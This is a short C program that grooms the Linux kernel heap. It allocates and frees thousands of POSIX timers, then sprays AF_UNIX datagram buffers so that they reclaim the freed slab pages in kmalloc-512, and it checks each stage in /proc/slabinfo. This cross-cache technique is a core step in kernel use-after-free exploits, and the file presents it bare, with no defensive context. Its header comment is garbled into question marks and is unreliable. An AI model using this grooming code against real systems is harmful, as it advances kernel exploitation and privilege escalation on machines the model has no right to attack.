/* 98260 ???????????
 *   1) ??? posix_timers_cache??rder-1, 29 objs/slab?? *   2) ?????? -> ??? buddy??labdata ??? min_partial?? *   3) AF_UNIX dgram ??192B ??? -> skb head ??? kmalloc-512??rder-2?? *      ?????????????????? order-1 ??????????????????
 * ?????/proc/slabinfo??id2000 ?????????? */
#define _GNU_SOURCE
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

static void sh(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char l[512];
    if (!f)
        return;
    while (fgets(l, sizeof l, f))
        if (!strncmp(l, "posix_timers_cache ", 19) ||
            !strncmp(l, "kmalloc-512 ", 12) ||
            !strncmp(l, "kmalloc-1k ", 11))
            printf("%-11s %s", tag, l);
    fclose(f);
}

#define NT 12000
static timer_t t[NT];

int main(int argc, char **argv)
{
    struct sigevent sev;
    int sends = (argc > 1) ? atoi(argv[1]) : 300;
    int i, nsp = 0, ok = 0;
    int fd[800];
    char buf[192];

    setvbuf(stdout, NULL, _IONBF, 0);
    memset(&sev, 0, sizeof sev);
    sev.sigev_notify = SIGEV_NONE;
    memset(buf, 0x41, sizeof buf);
    if (sends > 380)
        sends = 380;

    sh("base");
    for (i = 0; i < NT; i++)
        if (timer_create(CLOCK_MONOTONIC, &sev, &t[i]) == 0)
            ok++;
    printf("timers=%d\n", ok);
    sh("alloc");
    for (i = 0; i < NT; i++)
        if (t[i])
            timer_delete(t[i]);
    sh("freed");
    for (i = 0; i < sends; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, &fd[2 * nsp]) < 0)
            break;
        if (send(fd[2 * nsp], buf, sizeof buf, 0) < 0) {
            close(fd[2 * nsp]);
            close(fd[2 * nsp + 1]);
            break;
        }
        nsp++;
    }
    printf("sends=%d\n", nsp);
    sh("spray");
    return 0;
}
